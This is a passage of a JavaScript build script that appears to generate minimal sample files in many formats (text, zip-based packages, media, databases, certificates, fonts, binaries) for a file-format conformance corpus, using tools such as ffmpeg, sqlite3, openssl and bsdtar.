    ld: 'SECTIONS\n{\n  . = 0x1000;\n  .text : { *(.text) }\n}\n', len: '1\n2\n3\n', lgpl: 'GNU LESSER GENERAL PUBLIC LICENSE\nVersion 3, 29 June 2007\n', lrc: '[ti:Conformance]\n[00:01.00]Hello\n[00:02.00]World\n',
    lua: 'local function f(x) return x * 2 end\nprint(f(2))\n', mako: '<h1>${title}</h1>\n% for i in items:\n<li>${i}</li>\n% endfor\n', mdc: '---\ndescription: conformance\n---\n\n# Rule\n', mdown: TEXT_VALID.md,
    mdx: 'import A from "./a"\n\n# Hello\n\n<A />\n', mplstyle: 'axes.grid: True\nlines.linewidth: 2\n', n3: '@prefix : <http://example.com/> .\n:a :b :c .\n', njs: 'function f(r) { r.return(200, "ok"); }\nexport default { f };\n',
    notice: 'Conformance sample\nCopyright 2026\n', nu: 'let x = 1\n$x + 1\n', openapi: J({ openapi: '3.0.0', info: { title: 'Conf', version: '1' }, paths: {} }), opml: X('<opml version="2.0"><head><title>c</title></head><body><outline text="a"/></body></opml>'),
    orig: 'original file before a merge\n', owl: X('<rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#" xmlns:owl="http://www.w3.org/2002/07/owl#"><owl:Class rdf:about="http://example.com/A"/></rdf:RDF>'),
    pbxproj: '// !$*UTF8*$!\n{\n\tarchiveVersion = 1;\n\tclasses = {\n\t};\n\tobjectVersion = 56;\n\tobjects = {\n\t};\n\trootObject = 0;\n}\n', pdl: 'x = 1\n', pid: '12345\n',
    plantuml: '@startuml\nAlice -> Bob: hi\n@enduml\n', priors: '0.5 0.5\n', props: X('<Project><PropertyGroup><A>1</A></PropertyGroup></Project>'), proto: 'syntax = "proto3";\nmessage A {\n  int32 id = 1;\n}\n',
    ps1xml: X('<Configuration><ViewDefinitions/></Configuration>'), psd1: "@{\n    ModuleVersion = '1.0'\n}\n", psm1: 'function Get-Conf { "ok" }\nExport-ModuleMember -Function Get-Conf\n', puml: '@startuml\nA -> B\n@enduml\n',
    pxd: 'cdef int f(int x)\n', pxi: 'cdef int g = 1\n', pyf: 'python module conf\n  interface\n    subroutine f(x)\n      real :: x\n    end subroutine f\n  end interface\nend python module conf\n', pyx: 'def f(int x):\n    return x * 2\n',
    qmd: '---\ntitle: Conformance\n---\n\n# Hello\n', rdf: X('<rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"><rdf:Description rdf:about="http://example.com/a"/></rdf:RDF>'),
    renv: '{\n  "R": { "Version": "4.3.0", "Repositories": [] },\n  "Packages": {}\n}\n', rels: X('<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="t" Target="a.xml"/></Relationships>'),
    rest: 'GET https://example.com/ HTTP/1.1\n', resx: X('<root><data name="Hello" xml:space="preserve"><value>World</value></data></root>'), rmd: '---\ntitle: Conformance\n---\n\n```{r}\n1 + 1\n```\n',
    rockspec: 'package = "conf"\nversion = "1.0-1"\nsource = { url = "https://example.com/conf.tar.gz" }\nbuild = { type = "builtin" }\n', rs: 'fn main() {\n    println!("hi");\n}\n',
    sdf: X('<sdf version="1.7"><model name="m"/></sdf>'), sha256: 'e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855  empty.txt\n', smali: '.class public Lconf;\n.super Ljava/lang/Object;\n',
    srt: '1\n00:00:01,000 --> 00:00:02,000\nHello\n\n2\n00:00:03,000 --> 00:00:04,000\nWorld\n', stat: 'size=0\n', svelte: '<script>\n  let n = 0;\n</script>\n<button on:click={() => n++}>{n}</button>\n',
    swagger: J({ swagger: '2.0', info: { title: 'Conf', version: '1' }, paths: {} }), swift: 'print("hi")\n', swiftdeps: 'version: 1\n', sysml: 'package Conf {\n  part def A;\n}\n', tab_i: '1\t2\n',
    targets: X('<Project><Target Name="T"/></Project>'), textile: 'h1. Conformance\n\nA *bold* paragraph.\n', thrift: 'struct A {\n  1: i32 id\n}\n', tmlanguage: X('<plist version="1.0"><dict><key>name</key><string>Conf</string><key>scopeName</key><string>source.conf</string><key>patterns</key><array/></dict></plist>'),
    tmx: X('<tmx version="1.4"><header srclang="en"/><body><tu><tuv xml:lang="en"><seg>a</seg></tuv></tu></body></tmx>'), toml: 'title = "conf"\n[owner]\nname = "t"\n', topojson: J({ type: 'Topology', objects: {}, arcs: [] }),
    tpl: '<h1>{{ .Title }}</h1>\n', trace: J({ traceEvents: [{ name: 'a', ph: 'X', ts: 0, dur: 1, pid: 1, tid: 1 }] }), tsx: 'export const A = (p: { n: number }) => <div>{p.n}</div>;\n',
    ttl: '@prefix : <http://example.com/> .\n:a :b :c .\n', vbproj: X('<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup></Project>'),
    vcxproj: X('<Project DefaultTargets="Build" xmlns="http://schemas.microsoft.com/developer/msbuild/2003"/>'), fsproj: X('<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup></Project>'),
    vtt: 'WEBVTT\n\n00:00:01.000 --> 00:00:02.000\nHello\n', vue: '<template><div>{{ msg }}</div></template>\n<script>\nexport default { data: () => ({ msg: "hi" }) };\n</script>\n',
    wsdl: X('<definitions xmlns="http://schemas.xmlsoap.org/wsdl/" name="Conf"/>'), xaml: X('<Page xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation"><TextBlock Text="Hello"/></Page>'),
    xcconfig: 'PRODUCT_NAME = Conf\nSWIFT_VERSION = 5.0\n', xcscheme: X('<Scheme version="1.7"/>'), xib: X('<document type="com.apple.InterfaceBuilder3.CocoaTouch.XIB" version="3.0"/>'),
    xliff: X('<xliff version="1.2" xmlns="urn:oasis:names:tc:xliff:document:1.2"><file original="a" source-language="en" datatype="plaintext"><body><trans-unit id="1"><source>a</source></trans-unit></body></file></xliff>'),
    xrc: X('<resource version="2.5.3.0"><object class="wxFrame" name="f"/></resource>'), xsh: 'echo hi\n', xslt: X('<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"><xsl:template match="/"><out/></xsl:template></xsl:stylesheet>'),
    zsh: '#!/bin/zsh\nprint hi\n', mobileconfig: X('<plist version="1.0"><dict><key>PayloadType</key><string>Configuration</string><key>PayloadVersion</key><integer>1</integer></dict></plist>'),
    dot: 'digraph g {\n  a -> b;\n}\n', org: '* Heading\n** Sub\n- item\n', prisma: 'model User {\n  id Int @id\n  name String\n}\n', scad: 'cube([10, 10, 10]);\n', g4: 'grammar Conf;\nr : \'a\' ;\n',
    usd: TEXT_VALID.usda, topo: undefined,
});
delete TEXT_VALID.topo;
const padFits = (s) => s.padEnd(Math.ceil(s.length / 2880) * 2880);

const be32 = (n) => { const b = Buffer.alloc(4); b.writeUInt32BE(n >>> 0); return b; };
const le32 = (n) => { const b = Buffer.alloc(4); b.writeUInt32LE(n >>> 0); return b; };
const zipOf = async (entries, { stored = [] } = {}) => {
    const z = new JSZip();
    for (const [name, data] of entries) z.file(name, data, { date: new Date(Date.UTC(2026, 0, 1)), compression: stored.includes(name) ? 'STORE' : 'DEFLATE', createFolders: false });
    return z.generateAsync({ type: 'nodebuffer', platform: 'UNIX' });
};
const xml = (s) => '<?xml version="1.0" encoding="UTF-8"?>' + s;
const ZIP_BUILDERS = {
    zip: ['real-generated', () => [['readme.txt', 'conformance zip\n'], ['dir/data.csv', 'a,b\n1,2\n']]],
    jar: ['real-generated', () => [['META-INF/MANIFEST.MF', 'Manifest-Version: 1.0\r\nMain-Class: Main\r\n\r\n'], ['Main.txt', 'jar sample\n']]],
    war: ['real-generated', () => [['META-INF/MANIFEST.MF', 'Manifest-Version: 1.0\r\n\r\n'], ['WEB-INF/web.xml', xml('<web-app/>')], ['index.html', '<p>war</p>']]],
    ear: ['real-generated', () => [['META-INF/MANIFEST.MF', 'Manifest-Version: 1.0\r\n\r\n'], ['META-INF/application.xml', xml('<application/>')]]],
    aar: ['handbuilt', () => [['AndroidManifest.xml', xml('<manifest package="a.b"/>')], ['classes.jar', 'x'], ['R.txt', '']]],
    aab: ['handbuilt', () => [['BundleConfig.pb', 'x'], ['base/manifest/AndroidManifest.xml', 'x']]],
    apk: ['handbuilt', () => [['AndroidManifest.xml', 'x'], ['classes.dex', 'dex\n035\0'], ['META-INF/MANIFEST.MF', 'Manifest-Version: 1.0\r\n\r\n']]],
    vsix: ['real-generated', () => [['[Content_Types].xml', xml('<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="json" ContentType="application/json"/><Default Extension="vsixmanifest" ContentType="text/xml"/></Types>')], ['extension.vsixmanifest', xml('<PackageManifest Version="2.0.0" xmlns="http://schemas.microsoft.com/developer/vsx-schema/2011"><Metadata><Identity Language="en-US" Id="conf" Version="1.0.0" Publisher="test"/><DisplayName>conf</DisplayName></Metadata><Installation><InstallationTarget Id="Microsoft.VisualStudio.Code"/></Installation><Assets/></PackageManifest>')], ['extension/package.json', '{"name":"conf","version":"1.0.0","publisher":"test","engines":{"vscode":"^1.75.0"}}']]],
    whl: ['real-generated', () => [['conf-1.0.dist-info/METADATA', 'Metadata-Version: 2.1\nName: conf\nVersion: 1.0\n'], ['conf-1.0.dist-info/WHEEL', 'Wheel-Version: 1.0\nGenerator: conformance\nRoot-Is-Purelib: true\nTag: py3-none-any\n'], ['conf/__init__.py', '']]],
    nupkg: ['real-generated', () => [['[Content_Types].xml', xml('<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="nuspec" ContentType="application/octet"/></Types>')], ['conf.nuspec', xml('<package xmlns="http://schemas.microsoft.com/packaging/2013/05/nuspec.xsd"><metadata><id>conf</id><version>1.0.0</version><authors>t</authors><description>d</description></metadata></package>')]]],
    xpi: ['real-generated', () => [['manifest.json', '{"manifest_version":2,"name":"conf","version":"1.0"}']]],
    egg: ['real-generated', () => [['EGG-INFO/PKG-INFO', 'Metadata-Version: 1.0\nName: conf\nVersion: 1.0\n'], ['conf.py', '']]],
    cbz: ['real-generated', () => [['001.png', Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR4nGP4z8DwHwAFAAH/q842iQAAAABJRU5ErkJggg==', 'base64')]]],
    kmz: ['real-generated', () => [['doc.kml', TEXT_VALID.kml]]],
    epub: ['real-generated', () => [['mimetype', 'application/epub+zip'], ['META-INF/container.xml', xml('<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>')], ['content.opf', xml('<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="id"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="id">urn:uuid:1</dc:identifier><dc:title>Conformance</dc:title><dc:language>en</dc:language></metadata><manifest><item id="c" href="c.xhtml" media-type="application/xhtml+xml"/></manifest><spine><itemref idref="c"/></spine></package>')], ['c.xhtml', xml('<html xmlns="http://www.w3.org/1999/xhtml"><head><title>c</title></head><body><p>Hello.</p></body></html>')]], ['mimetype']],
    ipa: ['handbuilt', () => [['Payload/App.app/Info.plist', xml('<plist version="1.0"><dict><key>CFBundleName</key><string>App</string></dict></plist>')]]],
    appx: ['handbuilt', () => [['[Content_Types].xml', xml('<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/vnd.ms-appx.manifest+xml"/></Types>')], ['AppxManifest.xml', xml('<Package xmlns="http://schemas.microsoft.com/appx/manifest/foundation/windows10"><Identity Name="conf" Publisher="CN=t" Version="1.0.0.0"/></Package>')]]],
    msix: ['handbuilt', () => [['[Content_Types].xml', xml('<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/vnd.ms-appx.manifest+xml"/></Types>')], ['AppxManifest.xml', xml('<Package xmlns="http://schemas.microsoft.com/appx/manifest/foundation/windows10"><Identity Name="conf" Publisher="CN=t" Version="1.0.0.0"/></Package>')]]],
    '3mf': ['handbuilt', () => [['[Content_Types].xml', xml('<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="model" ContentType="application/vnd.ms-package.3dmanufacturing-3dmodel+xml"/></Types>')], ['_rels/.rels', xml('<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Target="/3D/3dmodel.model" Id="rel0" Type="http://schemas.microsoft.com/3dmanufacturing/2013/01/3dmodel"/></Relationships>')], ['3D/3dmodel.model', xml('<model unit="millimeter" xmlns="http://schemas.microsoft.com/3dmanufacturing/core/2015/02"><resources><object id="1" type="model"><mesh><vertices><vertex x="0" y="0" z="0"/><vertex x="1" y="0" z="0"/><vertex x="0" y="1" z="0"/></vertices><triangles><triangle v1="0" v2="1" v3="2"/></triangles></mesh></object></resources><build><item objectid="1"/></build></model>')]]],
    usdz: ['handbuilt', () => [['model.usda', TEXT_VALID.usda]], ['model.usda']],
    npz: ['real-generated', null],
    pages: ['handbuilt', () => [['Index/Document.iwa', 'x'], ['Metadata/Properties.plist', xml('<plist version="1.0"><dict/></plist>')]]],
    numbers: ['handbuilt', () => [['Index/Document.iwa', 'x'], ['Metadata/Properties.plist', xml('<plist version="1.0"><dict/></plist>')]]],
    vsdx: ['handbuilt', () => [['[Content_Types].xml', xml('<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>')], ['visio/document.xml', xml('<VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>')]]],
    sketch: ['handbuilt', () => [['meta.json', '{"version":136,"app":"com.bohemiancoding.sketch3"}'], ['document.json', '{"_class":"document","pages":[]}'], ['pages/p1.json', '{"_class":"page","layers":[]}']]],
    fig: ['handbuilt', () => [['canvas.fig', 'fig-kiwi'], ['meta.json', '{"version":1}']]],
    xd: ['handbuilt', () => [['manifest', '{"children":[]}'], ['mimetype', 'application/vnd.adobe.xd']]],
};

const PY = {
    npy: 'import numpy as np,sys;np.save(sys.argv[1],np.arange(12,dtype="<i4").reshape(3,4),allow_pickle=False)',
    npz: 'import numpy as np,sys;np.savez(sys.argv[1],a=np.arange(6,dtype="<f4"),b=np.eye(2))',
    pkl: 'import pickle,sys;pickle.dump({"a":[1,2,3],"b":"text"},open(sys.argv[1],"wb"),protocol=4)',
    dta: 'import pandas as pd,sys;pd.DataFrame({"id":[1,2],"name":["a","b"]}).to_stata(sys.argv[1],write_index=False,version=118)',
    pyc: 'import py_compile,sys,os\nopen(sys.argv[1]+".py","w").write("x = 1\\n")\npy_compile.compile(sys.argv[1]+".py",cfile=sys.argv[1],doraise=True,invalidation_mode=py_compile.PycInvalidationMode.UNCHECKED_HASH)\nos.unlink(sys.argv[1]+".py")',
    'db-wal': 'import sqlite3,sys,shutil,os\np=sys.argv[1]+".src.db"\nc=sqlite3.connect(p);c.execute("pragma journal_mode=wal");c.execute("pragma wal_autocheckpoint=0");c.execute("create table t(a)");c.executemany("insert into t values(?)",[(i,) for i in range(50)]);c.commit()\nshutil.copy(p+"-wal",sys.argv[1])\nc.close()',
    'db-shm': 'import sqlite3,sys,shutil,os\np=sys.argv[1]+".src.db"\nc=sqlite3.connect(p);c.execute("pragma journal_mode=wal");c.execute("pragma wal_autocheckpoint=0");c.execute("create table t(a)");c.executemany("insert into t values(?)",[(i,) for i in range(50)]);c.commit()\nshutil.copy(p+"-shm",sys.argv[1])\nc.close()',
};

/** Returns [source, note] on success, undefined when no generator applies. May throw when a tool fails. */
async function generate(ext, dest) {
    const f = (n) => wfile(n);
    if (OFFICE_CONVERT[ext]) { copyFileSync(officeBase(ext), dest); return ['real-generated', 'soffice']; }
    if (CT_PATCH[ext]) {
        const [from, needle, repl] = CT_PATCH[ext];
        const z = await JSZip.loadAsync(readFileSync(officeBase(from)));
        const ct = (await z.file('[Content_Types].xml').async('string'));
        if (!ct.includes(needle)) throw new Error('content type not found');
        z.file('[Content_Types].xml', ct.replace(new RegExp('application/vnd\\.[^"]*' + needle.replace(/[+.]/g, '\\$&')), repl));
        writeFileSync(dest, await z.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' }));
        return ['real-generated', `soffice ${from} with the main content type rewritten to ${repl}`];
    }
    if (ext === 'ai') { copyFileSync(officeBase('pdf'), dest); return ['real-generated', 'soffice PDF (Illustrator files are PDF-compatible)']; }
    if (ext === 'pdf') { copyFileSync(officeBase('pdf'), dest); return ['real-generated', 'soffice']; }
    if (ext in FFMPEG_AUDIO) {
        run('ffmpeg', ['-y', '-v', 'error', '-f', 'lavfi', '-i', 'sine=frequency=440:duration=1', ...FFMPEG_AUDIO[ext], '-fflags', '+bitexact', '-map_metadata', '-1', dest]);
        return ['real-generated', 'ffmpeg sine tone'];
    }
    if (FFMPEG_VIDEO.includes(ext)) {
        run('ffmpeg', ['-y', '-v', 'error', '-f', 'lavfi', '-i', 'testsrc=duration=1:size=176x144:rate=25', '-f', 'lavfi', '-i', 'sine=frequency=440:duration=1', '-shortest', ...(ext === 'mpg' ? ['-f', 'mpeg', '-c:v', 'mpeg1video', '-c:a', 'mp2'] : []), '-fflags', '+bitexact', '-map_metadata', '-1', dest]);
        return ['real-generated', 'ffmpeg test pattern'];
    }
    if (ext === 'apng') { run('ffmpeg', ['-y', '-v', 'error', '-f', 'lavfi', '-i', 'testsrc=duration=1:size=64x48:rate=5', '-f', 'apng', dest]); return ['real-generated', 'ffmpeg']; }
    if (ext === 'exr' || ext === 'jp2') { run('ffmpeg', ['-y', '-v', 'error', '-f', 'lavfi', '-i', 'testsrc=size=64x48:rate=1', '-frames:v', '1', '-c:v', ext === 'exr' ? 'exr' : 'jpeg2000', dest]); return ['real-generated', 'ffmpeg test pattern']; }
    if (ext in MAGICK) { run('magick', ['rose:', ...MAGICK[ext], ...(ext === 'jpg' ? ['-quality', '80'] : []), dest]); return ['real-generated', 'magick rose:']; }
    if (ext === 'svgz') { writeFileSync(dest, gzipSync(enc(TEXT_VALID.svg), { level: 9 })); return ['real-generated', 'gzip of the svg sample']; }
    if (SQLITE_FAMILY.has(ext)) { run('sqlite3', [dest, SQL]); return ['real-generated', 'sqlite3']; }
    if (ext === 'mbtiles') { run('sqlite3', [dest, "create table metadata(name text, value text); insert into metadata values('name','conf'),('format','png'); create table tiles(zoom_level integer, tile_column integer, tile_row integer, tile_data blob); insert into tiles values(0,0,0,x'89504e470d0a1a0a');"]); return ['handbuilt', 'sqlite3 with the MBTiles schema']; }
    if (ext === 'gpkg') { run('sqlite3', [dest, "pragma application_id=1196444487; pragma user_version=10300; create table gpkg_spatial_ref_sys(srs_name text not null, srs_id integer primary key, organization text not null, organization_coordsys_id integer not null, definition text not null, description text); insert into gpkg_spatial_ref_sys values('WGS 84',4326,'EPSG',4326,'undefined',null); create table gpkg_contents(table_name text primary key, data_type text not null, identifier text, description text default '', last_change text not null default '2026-01-01T00:00:00.000Z', min_x double, min_y double, max_x double, max_y double, srs_id integer);"]); return ['handbuilt', 'sqlite3 with the GeoPackage core tables']; }
    if (PY[ext]) { py(PY[ext], dest); return ['real-generated', ext.startsWith('db-') ? 'python sqlite3 in WAL mode' : 'python3 / stdlib or installed library']; }
    if (ext === 'tar' || ext === 'tgz' || ext === 'txz' || ext === 'tbz2' || ext === 'tbz' || ext === 'tzst' || ext === '7z' || ext === 'iso') {
        const src = f('tarsrc'); if (!existsSync(src)) { mkdirSync(src); writeFileSync(join(src, 'a.txt'), 'conformance a\n'); writeFileSync(join(src, 'b.txt'), 'conformance b\n'); }
        const fmt = { tar: ['--format', 'ustar'], tgz: ['-z'], txz: ['-J'], tbz2: ['-j'], tbz: ['-j'], tzst: ['--zstd'], '7z': ['--format', '7zip'], iso: ['--format', 'iso9660'] }[ext];
        run('bsdtar', ['--no-xattrs', '-c', ...fmt, '-f', dest, '-C', src, 'a.txt', 'b.txt']);
        return ['real-generated', 'bsdtar'];
    }
    if (['gz', 'xz', 'bz2', 'zst', 'lzma'].includes(ext)) {
        const data = enc('conformance stream\n'.repeat(40));
        const cmd = { gz: ['gzip', '-9', '-n', '-c'], xz: ['xz', '-c'], bz2: ['bzip2', '-c'], zst: ['zstd', '-q', '-c'], lzma: ['xz', '--format=lzma', '-c'] }[ext];
        writeFileSync(dest, run(cmd[0], cmd.slice(1), { input: data }));
        return ['real-generated', cmd[0]];
    }
    if (ext === 'deflate') { writeFileSync(dest, deflateRawSync(enc('conformance stream\n'.repeat(40)))); return ['real-generated', 'node zlib raw deflate']; }
    if (ext in ZIP_BUILDERS && ZIP_BUILDERS[ext][1]) {
        const [, build, stored] = ZIP_BUILDERS[ext];
        let buf = await zipOf(build().map(([n, d]) => [n, typeof d === 'string' ? enc(d) : d]), { stored });
        if (ext === 'crx') buf = Buffer.concat([enc('Cr24'), le32(2), le32(0), le32(0), buf]);
        writeFileSync(dest, buf);
        return [ZIP_BUILDERS[ext][0], ZIP_BUILDERS[ext][0] === 'handbuilt' ? 'minimal zip container, structure written by hand' : 'jszip container'];
    }
    if (ext === 'crx') { writeFileSync(dest, Buffer.concat([enc('Cr24'), le32(2), le32(0), le32(0), await zipOf([['manifest.json', enc('{"manifest_version":3,"name":"conf","version":"1"}')]])])); return ['handbuilt', 'CRX2 header (no key or signature) around a zip']; }
    if (['pem', 'crt', 'cer', 'csr', 'der', 'key', 'pub', 'p12', 'pfx', 'jks', 'gpg', 'pgp', 'asc'].includes(ext)) return generateCrypto(ext, dest);
    if (ext === 'ttf' || ext === 'otf' || ext === 'woff' || ext === 'woff2') {
        py('from fontTools.fontBuilder import FontBuilder\nfrom fontTools.pens.ttGlyphPen import TTGlyphPen\nimport sys\nfb=FontBuilder(1000,isTTF=True)\nfb.setupGlyphOrder([".notdef","A"])\nfb.setupCharacterMap({65:"A"})\npen=TTGlyphPen(None);pen.moveTo((0,0));pen.lineTo((0,700));pen.lineTo((500,700));pen.lineTo((500,0));pen.closePath()\nrect=pen.glyph()\nfb.setupGlyf({".notdef":rect,"A":rect})\nfb.setupHorizontalMetrics({".notdef":(600,0),"A":(600,0)})\nfb.setupHorizontalHeader(ascent=800,descent=-200)\nfb.setupNameTable({"familyName":"Conformance","styleName":"Regular"})\nfb.setupOS2()\nfb.setupPost()\nf=fb.font\nif sys.argv[2]=="woff": f.flavor="woff"\nif sys.argv[2]=="woff2": f.flavor="woff2"\nf.save(sys.argv[1])', dest, ext);
        return ['real-generated', 'fontTools FontBuilder'];
    }
    if (ext in TEXT_VALID || ext === 'fits') {
        const text = ext === 'fits' ? padFits(TEXT_VALID.fits) : TEXT_VALID[ext];
        writeFileSync(dest, enc(text));
        return ['handbuilt', 'small text file written by hand'];
    }
    const bin = HANDBUILT_BIN[ext];
    if (bin) { writeFileSync(dest, bin()); return ['handbuilt', 'minimal binary written by hand']; }
    if (['a', 'lib'].includes(ext)) { const o = f('obj.o'); writeFileSync(f('obj.c'), 'int conf(void){return 1;}\n'); run('cc', ['-c', f('obj.c'), '-o', o]); run('ar', ['rcs', dest, o]); return ['real-generated', 'cc and ar']; }
    if (ext === 'o') { writeFileSync(f('obj2.c'), 'int conf(void){return 1;}\n'); run('cc', ['-c', f('obj2.c'), '-o', dest]); return ['real-generated', 'cc']; }
    if (ext === 'dylib' || ext === 'so') { writeFileSync(f('lib.c'), 'int conf(void){return 1;}\n'); run('cc', ['-shared', f('lib.c'), '-o', dest]); return ['real-generated', 'cc -shared']; }
    if (ext === 'scpt') { run('osacompile', ['-o', dest, '-e', 'return 1']); return ['real-generated', 'osacompile']; }
    if (ext === 'pkg') { run('pkgbuild', ['--nopayload', '--identifier', 'test.conformance', '--version', '1', dest]); return ['real-generated', 'pkgbuild']; }
    if (ext === 'dmg') { const stem = f('disk'); run('hdiutil', ['create', '-size', '2m', '-fs', 'HFS+', '-volname', 'conf', '-ov', stem]); copyFileSync(stem + '.dmg', dest); return ['real-generated', 'hdiutil']; }
    return undefined;
}

function generateCrypto(ext, dest) {
    const key = wfile('k.pem'); const crt = wfile('c.pem'); const csr = wfile('r.csr');
    if (!existsSync(key)) {
        run('openssl', ['ecparam', '-genkey', '-name', 'prime256v1', '-noout', '-out', key]);
        run('openssl', ['req', '-new', '-x509', '-key', key, '-subj', '/CN=conformance.test', '-days', '3650', '-out', crt]);
        run('openssl', ['req', '-new', '-key', key, '-subj', '/CN=conformance.test', '-out', csr]);
    }
    const note = (tool) => ['real-generated', `${tool}; throwaway key made for this corpus`];
    if (ext === 'pem' || ext === 'crt' || ext === 'cer') { copyFileSync(crt, dest); return note('openssl x509'); }
    if (ext === 'csr') { copyFileSync(csr, dest); return note('openssl req'); }
    if (ext === 'der') { run('openssl', ['x509', '-in', crt, '-outform', 'der', '-out', dest]); return note('openssl x509 -outform der'); }
    if (ext === 'key') { copyFileSync(key, dest); return note('openssl ecparam'); }
    if (ext === 'pub') { run('openssl', ['ec', '-in', key, '-pubout', '-out', dest]); return note('openssl ec -pubout'); }
    if (ext === 'p12' || ext === 'pfx') { run('openssl', ['pkcs12', '-export', '-inkey', key, '-in', crt, '-passout', 'pass:conformance', '-out', dest]); return note('openssl pkcs12'); }
    if (ext === 'jks') { const jks = wfile('k.jks'); if (existsSync(jks)) unlinkSync(jks); run('keytool', ['-genkeypair', '-alias', 'conf', '-keyalg', 'RSA', '-keysize', '2048', '-dname', 'CN=conformance.test', '-storepass', 'conformance', '-keypass', 'conformance', '-keystore', jks, '-validity', '3650', '-storetype', 'JKS']); copyFileSync(jks, dest); return note('keytool'); }
    const home = wfile('gnupg'); mkdirSync(home, { recursive: true, mode: 0o700 }); writeFileSync(wfile('msg.txt'), 'conformance message\n');
    run('gpg', ['--homedir', home, '--batch', '--yes', '--pinentry-mode', 'loopback', '--passphrase', 'conformance', '--symmetric', ...(ext === 'asc' ? ['--armor'] : []), '-o', dest, wfile('msg.txt')]);
    return note('gpg --symmetric');
}

const HANDBUILT_BIN = {
    pcap: () => Buffer.concat([Buffer.from('d4c3b2a1', 'hex'), Buffer.from('02000400', 'hex'), Buffer.alloc(8), le32(65535), le32(1)]),
    pcapng: () => Buffer.concat([Buffer.from('0a0d0d0a', 'hex'), le32(28), Buffer.from('4d3c2b1a', 'hex'), Buffer.from('01000000', 'hex'), Buffer.alloc(8, 0xff), le32(28)]),
    glb: () => { const j = enc('{"asset":{"version":"2.0"}}   '); const jj = j.subarray(0, j.length - (j.length % 4)); return Buffer.concat([enc('glTF'), le32(2), le32(20 + jj.length), le32(jj.length), enc('JSON'), jj]); },
    asar: () => { const j = enc('{"files":{"a.txt":{"size":5,"offset":"0"}}}'); const pad = (4 - (j.length % 4)) % 4; return Buffer.concat([le32(4), le32(8 + j.length + pad), le32(4 + j.length + pad), le32(j.length), j, Buffer.alloc(pad), enc('hello')]); },
    lnk: () => { const b = Buffer.alloc(76); b.writeUInt32LE(0x4c, 0); Buffer.from('0114020000000000c000000000000046', 'hex').copy(b, 4); return b; },
    ani: () => Buffer.concat([enc('RIFF'), le32(4 + 8 + 36), enc('ACON'), enc('anih'), le32(36), le32(36), Buffer.alloc(32)]),
    shp: () => { const b = Buffer.alloc(100); b.writeInt32BE(9994, 0); b.writeInt32BE(50, 24); b.writeInt32LE(1000, 28); b.writeInt32LE(1, 32); return b; },
    las: () => { const b = Buffer.alloc(247); b.write('LASF', 0, 'latin1'); b[24] = 1; b[25] = 2; b.writeUInt16LE(227, 94); b.writeUInt32LE(227, 96); b[104] = 0; b.writeUInt16LE(20, 105); b.writeUInt32LE(1, 107); for (const at of [131, 139, 147]) b.writeDoubleLE(0.01, at); b.writeInt32LE(100, 227); b.writeInt32LE(200, 231); b.writeInt32LE(300, 235); return b; },
    splat: () => Buffer.alloc(32), gsplat: () => Buffer.alloc(32),
    rds: () => gzipSync(Buffer.concat([enc('X\n'), be32(2), be32(0x030500), be32(0x020300), be32(254)])),
    safetensors: () => { const h = enc('{"w":{"dtype":"F32","shape":[2,3],"data_offsets":[0,24]}}'); const pad = (8 - (h.length % 8)) % 8; return Buffer.concat([Buffer.concat([le32(h.length + pad), le32(0)]), h, enc(' '.repeat(pad)), Buffer.alloc(24)]); },
    wasm: () => Buffer.from('0061736d01000000', 'hex'),
    gguf: () => Buffer.concat([enc('GGUF'), le32(3), Buffer.alloc(16)]),
    onnx: () => Buffer.from('08083a00', 'hex'),
    nc: () => Buffer.concat([enc('CDF\x01'), Buffer.alloc(28)]),
    mat: () => { const b = Buffer.alloc(128); b.write('MATLAB 5.0 MAT-file, conformance sample', 0, 'latin1'); b.fill(0x20, 39, 116); b.writeUInt16LE(0x0100, 124); b.write('IM', 126, 'latin1'); return b; },
    mid: () => Buffer.concat([enc('MThd'), be32(6), Buffer.from('000000010060', 'hex'), enc('MTrk'), be32(12), Buffer.from('00903c40', 'hex'), Buffer.from('60803c40', 'hex'), Buffer.from('00ff2f00', 'hex')]),
    avro: () => Buffer.concat([enc('Obj\x01'), Buffer.from([4, 0x16]), enc('avro.schema'), Buffer.from([0x0a]), enc('"null"'), Buffer.from([0x14]), enc('avro.codec'), Buffer.from([0x08]), enc('null'), Buffer.from([0]), Buffer.alloc(16, 0x5a)]),
    pcm: () => { const b = Buffer.alloc(16000); for (let i = 0; i < 8000; i++) b.writeInt16LE(Math.round(8000 * Math.sin(i / 10)), i * 2); return b; },
    torrent: () => Buffer.concat([enc('d8:announce22:http://example.com/ann4:infod6:lengthi5e4:name1:a12:piece lengthi16384e6:pieces20:'), Buffer.alloc(20, 1), enc('ee')]),
    rdb: () => Buffer.concat([enc('REDIS0009'), Buffer.from([0xff]), Buffer.alloc(8)]),
    pb: () => Buffer.from('0a04746573741002', 'hex'),
